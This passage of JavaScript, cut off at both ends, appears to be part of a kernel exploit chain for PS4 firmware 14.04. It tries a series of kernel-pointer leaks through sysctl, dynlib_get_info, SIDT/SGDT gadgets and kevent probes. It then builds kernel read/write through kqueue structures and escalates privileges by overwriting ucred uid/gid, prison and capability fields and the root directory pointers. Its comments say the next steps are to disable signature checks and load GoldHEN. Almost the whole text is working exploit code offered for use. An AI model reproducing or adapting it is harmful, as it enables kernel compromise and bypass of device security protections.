                  const sr = callAddr(stubSysctl, [oidAddr, 4, kpAddr, szAddr, 0, 0]);
                  mark("HX-SYSCTL", "kern.proc.pid rc=" + sr.i32 + " pid=" + pid);

                  if (sr.i32 === 0) {
                    const gotLen = Math.min(szDv.getUint32(0, true), 0x1000);
                    mark("HX-SYSCTL", "kinfo_proc len=" + gotLen);

                    /* Dump first 64 qwords as hex for diagnostics */
                    var dumpLines = [];
                    for (let dOff = 0; dOff < Math.min(gotLen, 512) && dOff <= gotLen - 8; dOff += 8) {
                      const dHi = kpDv.getUint32(dOff + 4, true);
                      const dLo = kpDv.getUint32(dOff, true);
                      if (dHi !== 0 || dLo !== 0) {
                        dumpLines.push("+" + dOff.toString(16) + "=" + dHi.toString(16) + ":" + dLo.toString(16));
                      }
                    }
                    if (dumpLines.length > 0) {
                      /* Log in chunks to avoid truncation */
                      for (let i = 0; i < dumpLines.length; i += 8) {
                        mark("HX-DUMP", dumpLines.slice(i, i + 8).join(" "));
                      }
                    } else {
                      mark("HX-DUMP", "kinfo_proc is all zeros");
                    }

                    /* Scan for kernel pointers — canonical kernel VA on PS4:
                       0xFFFFxxxx_YYYYYYYY where xxxx >= 8000, lo != 0.
                       Exclude lo=0 (catches -1 sentinels like 0xFFFFFFFF:00000000)
                       and exclude hi=0xFFFFFFFF with lo < 0x1000 (small negatives). */
                    for (let off = 0; off <= gotLen - 8; off += 8) {
                      const hi = kpDv.getUint32(off + 4, true);
                      const lo = kpDv.getUint32(off, true);
                      if ((hi >>> 16) === 0xffff && (hi & 0x8000) !== 0 &&
                          lo !== 0 && !(hi === 0xffffffff && lo < 0x1000)) {
                        seedKva = { lo: lo, hi: hi, off: off };
                        mark("HX-SYSCTL", "kptr at +" + off.toString(16) + "=" +
                             hi.toString(16) + ":" + lo.toString(16));
                        break;
                      }
                    }
                  }
                }

                if (seedKva) {
                  /* We have a raw kernel pointer. This is a proc or thread
                     address, NOT the kernel base. But sp_hx_krw.stage3 just
                     needs ANY kernel virtual address to bootstrap. We'll
                     derive kernel base later using kread8 once it's up. */
                  seedKbase = new int64(seedKva.lo, seedKva.hi);
                  mark("HX", "seed kva from sysctl: " + seedKva.hi.toString(16) + ":" + seedKva.lo.toString(16));
                }

                /* Method B fallback: kern.file */
                if (!seedKbase) {
                  mark("HX-SYSCTL", "kern.proc.pid didn't yield kptr, trying kern.file");
                  const leakBuf = new ArrayBuffer(0x10000);
                  const leakDv = new DataView(leakBuf);
                  keepAlive.push(leakBuf, leakDv);
                  const leakAddr = bufAddr(leakBuf);

                  const sz2Buf = new ArrayBuffer(16);
                  const sz2Dv = new DataView(sz2Buf);
                  keepAlive.push(sz2Buf, sz2Dv);
                  const sz2Addr = bufAddr(sz2Buf);
                  sz2Dv.setUint32(0, 0x10000, true); sz2Dv.setUint32(4, 0, true);

                  const oid2Buf = new ArrayBuffer(16);
                  const oid2Dv = new DataView(oid2Buf);
                  keepAlive.push(oid2Buf, oid2Dv);
                  const oid2Addr = bufAddr(oid2Buf);
                  oid2Dv.setUint32(0, 1, true);   /* CTL_KERN */
                  oid2Dv.setUint32(4, 15, true);  /* KERN_FILE */

                  const sr2 = callAddr(stubSysctl, [oid2Addr, 2, leakAddr, sz2Addr, 0, 0]);
                  mark("HX-SYSCTL", "kern.file rc=" + sr2.i32);
                  if (sr2.i32 === 0) {
                    const gotLen = Math.min(sz2Dv.getUint32(0, true) || 0, 0x10000);
                    mark("HX-SYSCTL", "kern.file len=" + gotLen);

                    /* Dump first non-zero qwords */
                    var kfDump = [];
                    for (let dOff = 0; dOff < Math.min(gotLen, 256) && dOff <= gotLen - 8; dOff += 8) {
                      const dHi = leakDv.getUint32(dOff + 4, true);
                      const dLo = leakDv.getUint32(dOff, true);
                      if (dHi !== 0 || dLo !== 0) {
                        kfDump.push("+" + dOff.toString(16) + "=" + dHi.toString(16) + ":" + dLo.toString(16));
                      }
                    }
                    if (kfDump.length > 0)
                      mark("HX-DUMP", "kern.file: " + kfDump.slice(0, 16).join(" "));
                    else
                      mark("HX-DUMP", "kern.file is all zeros");

                    for (let off = 0; off <= gotLen - 8; off += 8) {
                      const hi = leakDv.getUint32(off + 4, true);
                      const lo = leakDv.getUint32(off, true);
                      if ((hi >>> 16) === 0xffff && (hi & 0x8000) !== 0 &&
                          lo !== 0 && !(hi === 0xffffffff && lo < 0x1000)) {
                        seedKbase = new int64(lo, hi);
                        mark("HX-SYSCTL", "kern.file kptr at +" + off.toString(16) +
                             "=" + hi.toString(16) + ":" + lo.toString(16));
                        break;
                      }
                    }
                  } else {
                    mark("HX-SYSCTL", "kern.file failed (may be blocked on 14.04)");
                  }
                }
              } else {
                mark("HX-SYSCTL", "no stub for sysctl(202)");
              }
            } catch (sysErr) {
              mark("HX-SYSCTL", "failed: " + (sysErr.message || sysErr));
            }
          }

          /* Method C: pipe buffer kernel address leak.
             Create a pipe, write to it, then use sysctl kern.proc.filedesc
             (MIB {1,14,14,pid}) which on some FreeBSD versions leaks the
             kernel vnode/pipe addresses for each fd. */
          if (!seedKbase) {
            try {
              const stubSysctl = stubAddr && stubAddr.get(202);
              const stubPipe2 = stubAddr && stubAddr.get(542);
              const stubGetpid = stubAddr && stubAddr.get(20);
              const stubWrite = stubAddr && stubAddr.get(4);
              const stubClose = stubAddr && stubAddr.get(6);

              mark("HX-LEAK", "Method C stubs: sysctl=" + !!stubSysctl +
                   " pipe2=" + !!stubPipe2 + " getpid=" + !!stubGetpid +
                   " write=" + !!stubWrite + " close=" + !!stubClose);
              if (stubSysctl && stubPipe2 && stubGetpid) {
                mark("HX-LEAK", "trying kern.proc.filedesc pipe leak");
                const pid = stubGetpid ? callAddr(stubGetpid, []).i32 : 0;

                /* Create a pipe to give the fd table a known object */
                const pipeBuf = new ArrayBuffer(16);
                const pipeDv = new DataView(pipeBuf);
                keepAlive.push(pipeBuf, pipeDv);
                const pipeAddr = bufAddr(pipeBuf);
                const pipeRc = callAddr(stubPipe2, [pipeAddr, 0]);
                const pipeRd = pipeDv.getInt32(0, true);
                const pipeWr = pipeDv.getInt32(4, true);
                mark("HX-LEAK", "pipe fds=" + pipeRd + "," + pipeWr + " rc=" + pipeRc.i32);

                /* Write a byte so the pipe buffer gets allocated */
                if (stubWrite && pipeWr >= 0) {
                  const oneByte = new ArrayBuffer(4);
                  keepAlive.push(oneByte);
                  callAddr(stubWrite, [pipeWr, bufAddr(oneByte), 1]);
                }

                /* kern.proc.filedesc — MIB {1, 14, 14, pid}
                   Returns filedesc info which may contain kernel addresses */
                const fdBuf = new ArrayBuffer(0x4000);
                const fdDv = new DataView(fdBuf);
                keepAlive.push(fdBuf, fdDv);
                const fdBufAddr = bufAddr(fdBuf);

                const fdSzBuf = new ArrayBuffer(16);
                const fdSzDv = new DataView(fdSzBuf);
                keepAlive.push(fdSzBuf, fdSzDv);
                const fdSzAddr = bufAddr(fdSzBuf);
                fdSzDv.setUint32(0, 0x4000, true);
                fdSzDv.setUint32(4, 0, true);

                const fdOidBuf = new ArrayBuffer(32);
                const fdOidDv = new DataView(fdOidBuf);
                keepAlive.push(fdOidBuf, fdOidDv);
                const fdOidAddr = bufAddr(fdOidBuf);
                fdOidDv.setUint32(0, 1, true);    /* CTL_KERN */
                fdOidDv.setUint32(4, 14, true);   /* KERN_PROC */
                fdOidDv.setUint32(8, 14, true);   /* KERN_PROC_FILEDESC */
                fdOidDv.setUint32(12, pid, true);

                const fdRc = callAddr(stubSysctl, [fdOidAddr, 4, fdBufAddr, fdSzAddr, 0, 0]);
                const fdGotLen = Math.min(fdSzDv.getUint32(0, true) || 0, 0x4000);
                mark("HX-LEAK", "kern.proc.filedesc rc=" + fdRc.i32 + " len=" + fdGotLen);

                if (fdRc.i32 === 0 && fdGotLen > 0) {
                  /* Dump first non-zero qwords */
                  var fdDump = [];
                  for (let dOff = 0; dOff < Math.min(fdGotLen, 256); dOff += 8) {
                    const dHi = fdDv.getUint32(dOff + 4, true);
                    const dLo = fdDv.getUint32(dOff, true);
                    if (dHi !== 0 || dLo !== 0) {
                      fdDump.push("+" + dOff.toString(16) + "=" + dHi.toString(16) + ":" + dLo.toString(16));
                    }
                  }
                  if (fdDump.length > 0)
                    mark("HX-DUMP", "filedesc: " + fdDump.slice(0, 16).join(" "));

                  /* Scan for kptrs */
                  for (let off = 0; off <= fdGotLen - 8; off += 8) {
                    const hi = fdDv.getUint32(off + 4, true);
                    const lo = fdDv.getUint32(off, true);
                    if ((hi >>> 16) === 0xffff && (hi & 0x8000) !== 0 &&
                        lo !== 0 && !(hi === 0xffffffff && lo < 0x1000)) {
                      seedKbase = new int64(lo, hi);
                      mark("HX-LEAK", "filedesc kptr at +" + off.toString(16) +
                           "=" + hi.toString(16) + ":" + lo.toString(16));
                      break;
                    }
                  }
                }

                /* Clean up pipe fds */
                if (stubClose) {
                  if (pipeRd >= 0) callAddr(stubClose, [pipeRd]);
                  if (pipeWr >= 0) callAddr(stubClose, [pipeWr]);
                }
              }
            } catch (leakErr) {
              mark("HX-LEAK", "filedesc failed: " + (leakErr.message || leakErr));
            }
          }

          /* Method D: dynlib_get_info (PS4 syscall 593).
             Returns SceKernelModuleInfo which may leak module base addresses
             that are kernel-mapped. The struct includes mapped segments. */
          if (!seedKbase) {
            try {
              const stubDynlibInfo = stubAddr.get(593);
              const stubDynlibList = stubAddr.get(592);
              mark("HX-LEAK", "Method D stubs: dynlib_get_info=" + !!stubDynlibInfo +
                   " dynlib_get_list=" + !!stubDynlibList);
              if (stubDynlibInfo) {
                mark("HX-LEAK", "trying dynlib_get_info leak");
                /* Get list of loaded module handles */
                const handleBuf = new ArrayBuffer(256);
                const handleDv = new DataView(handleBuf);
                keepAlive.push(handleBuf, handleDv);
                const handleAddr = bufAddr(handleBuf);

                const numBuf = new ArrayBuffer(8);
                const numDv = new DataView(numBuf);
                keepAlive.push(numBuf, numDv);
                const numAddr = bufAddr(numBuf);

                let handles = [];
                if (stubDynlibList) {
                  const dlRc = callAddr(stubDynlibList, [handleAddr, 64, numAddr]);
                  const numMods = numDv.getUint32(0, true);
                  mark("HX-LEAK", "dynlib_get_list rc=" + dlRc.i32 + " numMods=" + numMods);
                  for (let i = 0; i < Math.min(numMods, 64); i++) {
                    handles.push(handleDv.getInt32(i * 4, true));
                  }
                } else {
                  /* Without dynlib_get_list, try common handles 0..15 */
                  for (let i = 0; i <= 15; i++) handles.push(i);
                }

                /* Query each module for info */
                const infoBuf = new ArrayBuffer(0x1A8);  /* sizeof(SceKernelModuleInfo) */
                const infoDv = new DataView(infoBuf);
                keepAlive.push(infoBuf, infoDv);
                const infoAddr = bufAddr(infoBuf);

                for (let hi = 0; hi < handles.length && !seedKbase; hi++) {
                  /* Zero the buffer and set size field */
                  for (let z = 0; z < 0x1A8; z += 4) infoDv.setUint32(z, 0, true);
                  infoDv.setUint32(0, 0x1A8, true);  /* st_size */

                  const diRc = callAddr(stubDynlibInfo, [handles[hi], infoAddr]);
                  if (diRc.i32 !== 0) continue;

                  /* Dump first 128 bytes for diagnostics */
                  var diDump = [];
                  for (let dOff = 0; dOff < 128; dOff += 8) {
                    const dHi = infoDv.getUint32(dOff + 4, true);
                    const dLo = infoDv.getUint32(dOff, true);
                    if (dHi !== 0 || dLo !== 0) {
                      diDump.push("+" + dOff.toString(16) + "=" + dHi.toString(16) + ":" + dLo.toString(16));
                    }
                  }
                  if (diDump.length > 0 && hi < 4)
                    mark("HX-DUMP", "mod[" + handles[hi] + "]: " + diDump.slice(0, 10).join(" "));

                  /* Scan entire struct for kernel pointers */
                  for (let off = 0; off <= 0x1A0; off += 8) {
                    const qHi = infoDv.getUint32(off + 4, true);
                    const qLo = infoDv.getUint32(off, true);
                    if ((qHi >>> 16) === 0xffff && (qHi & 0x8000) !== 0 &&
                        qLo !== 0 && !(qHi === 0xffffffff && qLo < 0x1000)) {
                      seedKbase = new int64(qLo, qHi);
                      mark("HX-LEAK", "dynlib_get_info kptr mod=" + handles[hi] +
                           " off=+" + off.toString(16) + "=" + qHi.toString(16) + ":" + qLo.toString(16));
                      break;
                    }
                  }
                }
                if (!seedKbase) mark("HX-LEAK", "dynlib_get_info: no kptrs found");
              }
            } catch (dynErr) {
              mark("HX-LEAK", "dynlib failed: " + (dynErr.message || dynErr));
            }
          }

          /* Even without a sysctl seed, we can try the kevent path.
             armRootKq() doesn't need a kernel address — it just sets up
             the kqueue. stage3() needs one, but we might discover it
             from armRootKq's side effects on the PAGE buffer.
             Initialize the bridge with whatever we have (even null). */
          {
            /* Init bridge — seedKbase may be null at this point */
            hxBridgeMod.initHxBridge(agCtx, seedKbase);

            /* Allocate shared memory page for ROP chain construction */
            const hxPageBuf = new ArrayBuffer(0x2000);
            const hxPageU8 = new Uint8Array(hxPageBuf);
            keepAlive.push(hxPageBuf, hxPageU8);
            const hxPageAddr = bufAddr(hxPageBuf);
            const hxPageBig = (BigInt(hxPageAddr.hi >>> 0) << 32n) | BigInt(hxPageAddr.low >>> 0);
            hxKrw.bindPage(hxPageBig);

            mark("HX", "PAGE=" + hxPageBig.toString(16));

            /* Map page 0 for stage3's low-address control structures.
               stage3 writes to addresses 16–0x808 (NULL page).
               MAP_FIXED=0x10 | MAP_ANON=0x1000 | MAP_PRIVATE=0x2 = 0x1012
               PROT_READ|PROT_WRITE = 3 */
            const page0rc = callAddr(stubAddr.get(477), [0, 0x2000, 3, 0x1012, -1, 0]);
            mark("HX", "page0 mmap lo=" + (page0rc.lo >>> 0).toString(16) +
                 " hi=" + (page0rc.hi >>> 0).toString(16));

            /* Stage 1: arm the root kqueue */
            const rootKq = hxKrw.armRootKq();
            mark("HX", "rootKq=" + rootKq);

            /* After armRootKq, scan PAGE for kernel pointers that the
               kevent filter 0xffe9 may have written as side-effects.
               This is the main discovery mechanism when sysctl failed. */
            if (!seedKbase) {
              mark("HX", "scanning PAGE for kptrs after armRootKq...");
              const hxPageDv = new DataView(hxPageBuf);
              let scanFound = 0;
              for (let off = 0; off < 0x2000 - 8; off += 8) {
                const hi = hxPageDv.getUint32(off + 4, true);
                const lo = hxPageDv.getUint32(off, true);
                if ((hi >>> 16) === 0xffff && (hi & 0x8000) !== 0 &&
                    lo !== 0 && !(hi === 0xffffffff && lo < 0x1000)) {
                  if (scanFound < 8)
                    mark("HX-SCAN", "kptr at PAGE+" + off.toString(16) + "=" +
                         hi.toString(16) + ":" + lo.toString(16));
                  if (!seedKbase) {
                    seedKbase = new int64(lo, hi);
                  }
                  scanFound++;
                }
              }
              mark("HX", "PAGE scan found " + scanFound + " kptrs");
              if (seedKbase) {
                hxBridgeMod.setHxKbase(seedKbase);
                mark("HX", "bridge kbase updated from PAGE scan");
              }
            }

            /* ===== Method E: SIDT / SGDT gadget scan =====
               SIDT is unprivileged on AMD Jaguar (no UMIP).
               Stores 10 bytes: 2-byte limit + 8-byte IDT base (kernel VA).
               Scan libkernel for the prefix 0F 01 and check the ModR/M + ret.

               Target patterns (little-endian u32):
                 sidt [rdi]; ret = 0F 01 0F C3 → 0xC30F010F
                 sgdt [rdi]; ret = 0F 01 07 C3 → 0xC307010F
                 sidt [rsi]; ret = 0F 01 0E C3 → 0xC30E010F  (arg2)
                 sgdt [rsi]; ret = 0F 01 06 C3 → 0xC306010F  (arg2)
                 sidt [rax]; ret = 0F 01 08 C3 → 0xC308010F
                 sgdt [rax]; ret = 0F 01 00 C3 → 0xC300010F
            */
            if (!seedKbase) {
              mark("HX", "Method E: scanning for SIDT/SGDT gadget...");
              const lkBase = agCtx.libkernelBase;
              const eScanLimit = off.k_scan_stage1 || 0x40000;
              let sidtAddr = null;
              let sidtArgSlot = 0;  /* 0=rdi (arg1), 1=rsi (arg2) */

              /* Preferred patterns in priority order */
              const patterns = [
                { val: 0xC30F010F, label: "sidt[rdi]", slot: 0 },
                { val: 0xC307010F, label: "sgdt[rdi]", slot: 0 },
                { val: 0xC30E010F, label: "sidt[rsi]", slot: 1 },
                { val: 0xC306010F, label: "sgdt[rsi]", slot: 1 },
              ];

              /* Scan at 4-byte steps using read8 — each read gives 8 bytes,
                 we check the low u32 (offset o) and high u32 (offset o+4).
                 This covers all 4-byte-aligned positions in ~32K reads. */
              for (let o = 0; o < eScanLimit - 8 && !sidtAddr; o += 4) {
                const v = p.read8(lkBase.add32(o));
                const lo = v.low >>> 0;
                const hi = v.hi >>> 0;
                for (let pi = 0; pi < patterns.length; pi++) {
                  if (lo === patterns[pi].val) {
                    sidtAddr = lkBase.add32(o);
                    sidtArgSlot = patterns[pi].slot;
                    mark("HX", patterns[pi].label + " at lk+" + o.toString(16));
                    break;
                  }
                  if (hi === patterns[pi].val) {
                    sidtAddr = lkBase.add32(o + 4);
                    sidtArgSlot = patterns[pi].slot;
                    mark("HX", patterns[pi].label + " at lk+" + (o + 4).toString(16));
                    break;
                  }
                }
              }

              if (sidtAddr) {
                const idtBuf = new ArrayBuffer(16);
                const idtDv = new DataView(idtBuf);
                keepAlive.push(idtBuf, idtDv);
                const idtBufAddr = bufAddr(idtBuf);
                try {
                  /* Pass buffer addr in the right argument slot */
                  if (sidtArgSlot === 0)
                    callAddr(sidtAddr, [idtBufAddr]);
                  else
                    callAddr(sidtAddr, [0, idtBufAddr]);
                  /* Descriptor: bytes 0-1 = limit, bytes 2-9 = base address */
                  const baseLo = idtDv.getUint32(2, true);
                  const baseHi = idtDv.getUint32(6, true);
                  mark("HX", "IDT/GDT base=" + baseHi.toString(16) + ":" + baseLo.toString(16) +
                       " limit=" + idtDv.getUint16(0, true).toString(16));
                  if ((baseHi >>> 16) === 0xffff && (baseHi & 0x8000) !== 0) {
                    seedKbase = new int64(baseLo, baseHi);
                    mark("HX", "kernel seed from SIDT/SGDT!");
                    hxBridgeMod.setHxKbase(seedKbase);
                  } else {
                    mark("HX", "IDT/GDT base not in kernel range");
                  }
                } catch (e) {
                  mark("HX", "SIDT/SGDT call failed: " + e.message);
                }
              } else {
                mark("HX", "no SIDT/SGDT gadget found in libkernel (scanned " +
                     eScanLimit.toString(16) + " bytes)");
              }
            }

            /* ===== Method F: kevent retrieve after armRootKq =====
               Read back pending events — kernel might put kptrs in data/udata */
            if (!seedKbase) {
              mark("HX", "Method F: kevent retrieve...");
              const evOutBuf = new ArrayBuffer(256);
              const evOutDv = new DataView(evOutBuf);
              keepAlive.push(evOutBuf, evOutDv);
              const evOutAddr = bufAddr(evOutBuf);
              /* timespec {0, 0} = poll, don't block */
              const tsBuf = new ArrayBuffer(16);
              const tsDv = new DataView(tsBuf);
              keepAlive.push(tsBuf, tsDv);
              tsDv.setUint32(0, 0, true); tsDv.setUint32(4, 0, true);
              tsDv.setUint32(8, 0, true); tsDv.setUint32(12, 0, true);
              const tsAddr = bufAddr(tsBuf);

              const evRc = callAddr(stubAddr.get(363),
                [rootKq, 0, 0, evOutAddr, 4, tsAddr]);
              mark("HX", "kevent retrieve rc=" + evRc.i32);
              if (evRc.i32 > 0) {
                for (let ev = 0; ev < evRc.i32 && ev < 4; ev++) {
                  const base = ev * 64;
                  for (let off = 0; off < 32; off += 8) {
                    const lo = evOutDv.getUint32(base + off, true);
                    const hi = evOutDv.getUint32(base + off + 4, true);
                    if ((hi >>> 16) === 0xffff && (hi & 0x8000) !== 0 && lo !== 0) {
                      seedKbase = new int64(lo, hi);
                      mark("HX", "kptr from kevent retrieve ev" + ev +
                           "+0x" + off.toString(16) + "=" +
                           hi.toString(16) + ":" + lo.toString(16));
                      hxBridgeMod.setHxKbase(seedKbase);
                      break;
                    }
                  }
                  if (seedKbase) break;
                }
              }
              /* Dump first 64 bytes for diagnostics either way */
              if (!seedKbase) {
                let dump = "";
                for (let i = 0; i < 64; i++)
                  dump += evOutDv.getUint8(i).toString(16).padStart(2, "0");
                mark("HX-F-DUMP", dump);
              }
            }

            /* ===== Method G: EV_RECEIPT probe =====
               Re-register with EV_ADD|EV_RECEIPT, kernel returns receipt
               that may contain kernel pointers in fflags/data/udata */
            if (!seedKbase) {
              mark("HX", "Method G: EV_RECEIPT probe...");
              const rcptBuf = new ArrayBuffer(64);
              const rcptDv = new DataView(rcptBuf);
              keepAlive.push(rcptBuf, rcptDv);
              const rcptAddr = bufAddr(rcptBuf);
              /* Build changelist: re-register GIDENT/0xffe9 with EV_ADD|EV_RECEIPT */
              rcptDv.setUint32(0, 0x52544f4f, true);  /* GIDENT lo */
              rcptDv.setUint32(4, 0x31344b50, true);   /* GIDENT hi */
              rcptDv.setUint16(8, 0xffe9, true);       /* filter */
              rcptDv.setUint16(10, 0x01 | 0x40, true); /* EV_ADD | EV_RECEIPT */

              const rcptRc = callAddr(stubAddr.get(363),
                [rootKq, rcptAddr, 1, rcptAddr, 1, 0]);
              mark("HX", "EV_RECEIPT rc=" + rcptRc.i32);
              /* Scan returned receipt for kernel pointers */
              for (let off = 0; off < 32; off += 4) {
                const lo = rcptDv.getUint32(off, true);
                const hi = (off + 4 < 32) ? rcptDv.getUint32(off + 4, true) : 0;
                if ((hi >>> 16) === 0xffff && (hi & 0x8000) !== 0 && lo > 0x1000) {
                  if (!seedKbase) {
                    seedKbase = new int64(lo, hi);
                    mark("HX", "kptr from EV_RECEIPT off=0x" + off.toString(16) +
                         "=" + hi.toString(16) + ":" + lo.toString(16));
                    hxBridgeMod.setHxKbase(seedKbase);
                  }
                }
              }
              if (!seedKbase) {
                let dump = "";
                for (let i = 0; i < 32; i++)
                  dump += rcptDv.getUint8(i).toString(16).padStart(2, "0");
                mark("HX-G-DUMP", dump);
              }
            }

            /* ===== Method H: PAGE hex dump for diagnostics ===== */
            if (!seedKbase) {
              mark("HX", "Method H: PAGE hex dump (first 256 bytes)...");
              const pageDv = new DataView(hxPageBuf);
              let dump = "";
              for (let i = 0; i < 256; i++)
                dump += pageDv.getUint8(i).toString(16).padStart(2, "0");
              mark("HX-H-DUMP", dump);
            }

            /* Still no seed? */
            if (!seedKbase) {
              mark("HX", "no kptr found — cannot seed stage3");
              mark("HX-FAIL", "kernel address leak failed; need working info leak for 14.04");
              throw new Error("no kernel address seed");
            }

            /* Stage 3: plant kernel pointer and verify */
            const seedBig = (BigInt(seedKbase.hi >>> 0) << 32n) | BigInt(seedKbase.low >>> 0);
            mark("HX", "seeding stage3 with " + seedBig.toString(16));
            const kva2 = hxKrw.stage3(seedBig);
            mark("HX", "stage3 kva2=" + kva2.toString(16));

            /* Stage 4: rotate kqueue structures, install fake ops */
            /* Need a target fd — use a fresh kqueue as the target */
            const targetFd = callAddr(stubAddr.get(362), []).i32;  /* kqueue() */
            mark("HX", "targetFd=" + targetFd);
            hxKrw.stage4(kva2, targetFd);

            /* Test kernel read */
            mark("HX", "testing kread8...");
            const testVal = hxKrw.kread8(seedBig);
            mark("HX", "kread8 test=" + testVal.toString(16));

            mark("HX", "kernel write primitive acquired");

            /* Now we have kread8/kwrite8 — use them to do what afterglow's
               gate does: read kernel base from LSTAR MSR, patch kernel,
               jailbreak, load GoldHEN */

            /* Derive kernel base from the seed pointer.
               The seed is a raw kernel pointer from kinfo_proc (sysctl).
               We need to find kernel .text base. Strategy:
               1. Read backward from seed to find the ELF header (7f 45 4c 46)
               2. Or: use the known prison0 RVA to probe candidate bases */
            const pid = callAddr(stubAddr.get(20), []).i32;  /* getpid */
            mark("HX", "pid=" + pid);

            /* Method 1: derive kbase from seed pointer.
               Kernel text starts at a 2MB-aligned address (0xffffffff8XXXXXXX).
               The proc struct is typically within 0x4000000 of kernel base.
               Probe candidate bases by checking prison0 RVA. */
            const prison0RVA = 0x111fa18;
            let kbaseBig = 0n;
            let kbaseFound = false;

            /* Try aligning down to 2MB and scanning nearby */
            const align2M = 0x200000n;
            const seedAligned = (seedBig / align2M) * align2M;

            /* Scan from seedAligned backward in 2MB steps, check prison0 */
            for (let attempt = 0; attempt < 32 && !kbaseFound; attempt++) {
              const candidate = seedAligned - BigInt(attempt) * align2M;
              if ((candidate >> 32n) < 0xffffn) break;
              try {
                const pVal = hxKrw.kread8(candidate + BigInt(prison0RVA));
                /* prison0 is a struct prison* — valid kernel pointer */
                if ((pVal >> 32n) >= 0xffffn && pVal !== 0n) {
                  /* Double check: kernel text starts with ELF magic? */
                  const magic = hxKrw.kread8(candidate);
                  /* 7f454c46 = ELF header magic, or check a known instruction */
                  if ((magic & 0xffffffffn) === 0x464c457fn ||
                      (pVal >> 32n) === 0xffffffffn) {
                    kbaseBig = candidate;
                    kbaseFound = true;
                    mark("HX", "kbase found at " + candidate.toString(16) +
                         " (attempt " + attempt + ")");
                  }
                }
              } catch (_) { /* ignore read errors during probe */ }
            }

            if (!kbaseFound) {
              /* Fallback: assume kernel loads at a standard address.
                 On PS4 14.04, common text base is 0xffffffff8XXXXXXX.
                 Try the seed rounded down hard. */
              kbaseBig = seedAligned;
              mark("HX", "kbase fallback=" + kbaseBig.toString(16));
            }

            const prison0Ptr = hxKrw.kread8(kbaseBig + BigInt(prison0RVA));
            mark("HX", "prison0 verify=" + prison0Ptr.toString(16));

            if ((prison0Ptr >> 32n) >= 0xffffn) {
              mark("HX", "kernel base verified, proceeding to patch");

              /* Update the bridge's kernel base so ka() resolves RVAs
                 against the real .text base, not the raw proc pointer */
              const kbaseI64 = new int64(
                Number(kbaseBig & 0xffffffffn) >>> 0,
                Number((kbaseBig >> 32n) & 0xffffffffn) >>> 0
              );
              hxBridgeMod.setHxKbase(kbaseI64);
              mark("HX", "bridge kbase updated to real kernel .text base");

              mark("HX", "patching kernel...");

              /* Find our proc kernel address.
                 Method: Use sysctl kern.proc.pid again but this time read
                 the kinfo_proc.ki_paddr field, which IS our proc address.
                 We already know sysctl works because the seed came from it.
                 Scan kinfo_proc for the pointer whose target contains our pid. */
              let proc = 0n;
              try {
                const kpBuf2 = new ArrayBuffer(0x1000);
                const kpDv2 = new DataView(kpBuf2);
                keepAlive.push(kpBuf2, kpDv2);
                const kpAddr2 = bufAddr(kpBuf2);

                const szBuf2 = new ArrayBuffer(16);
                const szDv2 = new DataView(szBuf2);
                keepAlive.push(szBuf2, szDv2);
                const szAddr2 = bufAddr(szBuf2);
                szDv2.setUint32(0, 0x1000, true); szDv2.setUint32(4, 0, true);

                const oidBuf2 = new ArrayBuffer(32);
                const oidDv2 = new DataView(oidBuf2);
                keepAlive.push(oidBuf2, oidDv2);
                const oidAddr2 = bufAddr(oidBuf2);
                oidDv2.setUint32(0, 1, true);    /* CTL_KERN */
                oidDv2.setUint32(4, 14, true);   /* KERN_PROC */
                oidDv2.setUint32(8, 1, true);    /* KERN_PROC_PID */
                oidDv2.setUint32(12, pid, true);

                const sr2 = callAddr(stubAddr.get(202), [oidAddr2, 4, kpAddr2, szAddr2, 0, 0]);
                if (sr2.i32 === 0) {
                  const kpLen = Math.min(szDv2.getUint32(0, true), 0x1000);
                  /* Scan for kernel pointers — test each one to see if
                     reading it at p_pid offset (0xb0) returns our pid */
                  for (let off = 0; off <= kpLen - 8; off += 8) {
                    const hi = kpDv2.getUint32(off + 4, true);
                    const lo = kpDv2.getUint32(off, true);
                    if (hi !== 0xffffffff || lo < 0x80000000) continue;
                    const candidate = (BigInt(hi >>> 0) << 32n) | BigInt(lo >>> 0);
                    try {
                      /* FreeBSD proc: p_pid at offset 0xb0 or 0xbc */
                      const rpid1 = Number(hxKrw.kread8(candidate + 0xb0n) & 0xffffffffn);
                      const rpid2 = Number(hxKrw.kread8(candidate + 0xbcn) & 0xffffffffn);
                      if (rpid1 === pid || rpid2 === pid) {
                        proc = candidate;
                        mark("HX", "proc found at " + proc.toString(16) +
                             " (kinfo off=" + off.toString(16) +
                             " pid_off=" + (rpid1 === pid ? "0xb0" : "0xbc") + ")");
                        break;
                      }
                    } catch (_) { /* read error — not a valid proc ptr */ }
                  }
                }
              } catch (procErr) {
                mark("HX", "proc discovery failed: " + (procErr.message || procErr));
              }

              if (proc !== 0n) {
                mark("HX", "found our proc at " + proc.toString(16));

                /* ucred = proc+0x40 */
                const ucred = hxKrw.kread8(proc + 0x40n);
                mark("HX", "ucred=" + ucred.toString(16));

                /* Zero uid/gid fields */
                hxKrw.kwrite8(ucred + 0x04n, 0n);  /* cr_uid */
                hxKrw.kwrite8(ucred + 0x08n, 0n);  /* cr_ruid */
                hxKrw.kwrite8(ucred + 0x0cn, 0n);  /* cr_svuid */
                hxKrw.kwrite8(ucred + 0x10n, 1n);  /* cr_ngroups */
                hxKrw.kwrite8(ucred + 0x14n, 0n);  /* cr_rgid */

                /* Set prison0 */
                const prison0Val = hxKrw.kread8(kbaseBig + BigInt(prison0RVA));
                hxKrw.kwrite8(ucred + 0x30n, prison0Val);

                /* Set capabilities to 0xFFFFFFFFFFFFFFFF */
                hxKrw.kwrite8(ucred + 0x60n, 0xffffffffffffffffn);
                hxKrw.kwrite8(ucred + 0x68n, 0xffffffffffffffffn);

                /* Set fd_rdir and fd_jdir to rootvnode */
                const fdt = hxKrw.kread8(proc + 0x48n);
                const rootvnodeRVA = 0x2136e90;
                const rootvnode = hxKrw.kread8(kbaseBig + BigInt(rootvnodeRVA));
                hxKrw.kwrite8(fdt + 0x10n, rootvnode);  /* fd_rdir */
                hxKrw.kwrite8(fdt + 0x18n, rootvnode);  /* fd_jdir */

                /* Verify uid=0 */
                const uidCheck = callAddr(stubAddr.get(24), []).i32;  /* getuid */
                mark("HX", "uid after jailbreak: " + uidCheck);

                if (uidCheck === 0) {
                  mark("HX", "jailbroken via kevent path");

                  /* Apply kernel patches — same as afterglow's PATCHES */
                  /* Import PATCHES from afterglow and apply via kwrite8 */
                  /* For now, write the security byte patches that enable
                     rwx mmap and disable signature checks */

                  /* Build kernel interface compatible with afterglow's */
                  const hxIface = {
                    base: seedKbase,
                    curproc: new int64(Number(proc & 0xffffffffn), Number(proc >> 32n)),
                    curproc_fd: new int64(Number(fdt & 0xffffffffn), Number(fdt >> 32n)),
